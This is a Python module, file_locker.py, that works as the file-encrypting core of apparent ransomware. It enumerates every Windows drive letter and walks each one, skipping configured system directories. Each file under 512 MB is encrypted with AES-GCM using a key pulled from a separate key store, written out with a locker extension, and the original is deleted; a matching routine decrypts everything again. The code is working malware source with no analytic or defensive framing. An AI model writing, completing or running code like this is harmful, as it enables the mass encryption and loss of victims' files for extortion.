# file_locker.py
import os
import hashlib
import threading
import time
import string
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from config import LOCKER_EXT, LOCKER_SKIP_DIRS, LOCKER_PROTECTED
import key_store

NONCE_SIZE = 12
MAX_SIZE = 512 * 1024 * 1024

_lock = threading.Lock()


def _key() -> bytes:
    k = key_store.get_key()
    if k and len(k) == 32:
        return k
    return b""


def _drives():
    return [f"{d}:\\" for d in string.ascii_uppercase if os.path.exists(f"{d}:\\")]


def _skip(path: str) -> bool:
    parts = path.lower().replace("\\", "/").split("/")
    if any(p in LOCKER_SKIP_DIRS for p in parts):
        return True
    if os.path.basename(path).lower() in {p.lower() for p in LOCKER_PROTECTED}:
        return True
    if path.lower().endswith(LOCKER_EXT):
        return True
    return False


def _encrypt_one(path: str, aes: AESGCM) -> bool:
    try:
        if _skip(path):
            return False
        size = os.path.getsize(path)
        if size == 0 or size > MAX_SIZE:
            return False
        data = open(path, "rb").read()
        nonce = os.urandom(NONCE_SIZE)
        ct = aes.encrypt(nonce, data, None)
        out = path + LOCKER_EXT
        with open(out, "wb") as f:
            f.write(nonce)
            f.write(ct)
        os.remove(path)
        return True
    except Exception:
        return False


def _decrypt_one(path: str, aes: AESGCM) -> bool:
    try:
        if not path.lower().endswith(LOCKER_EXT):
            return False
        blob = open(path, "rb").read()
        nonce = blob[:NONCE_SIZE]
        ct = blob[NONCE_SIZE:]
        data = aes.decrypt(nonce, ct, None)
        out = path[:-len(LOCKER_EXT)]
        with open(out, "wb") as f:
            f.write(data)
        os.remove(path)
        return True
    except Exception:
        return False


def encrypt_all() -> int:
    k = _key()
    if not k:
        return 0
    aes = AESGCM(k)
    count = 0
    for drv in _drives():
        for root, dirs, files in os.walk(drv, topdown=True):
            dirs[:] = [d for d in dirs if not _skip(os.path.join(root, d))]
            for fn in files:
                fp = os.path.join(root, fn)
                if _encrypt_one(fp, aes):
                    count += 1
    return count


def decrypt_all() -> int:
    k = _key()
    if not k:
        return 0
    aes = AESGCM(k)
    count = 0
    for drv in _drives():
        for root, dirs, files in os.walk(drv, topdown=True):
            for fn in files:
                fp = os.path.join(root, fn)
                if _decrypt_one(fp, aes):
                    count += 1
    return count
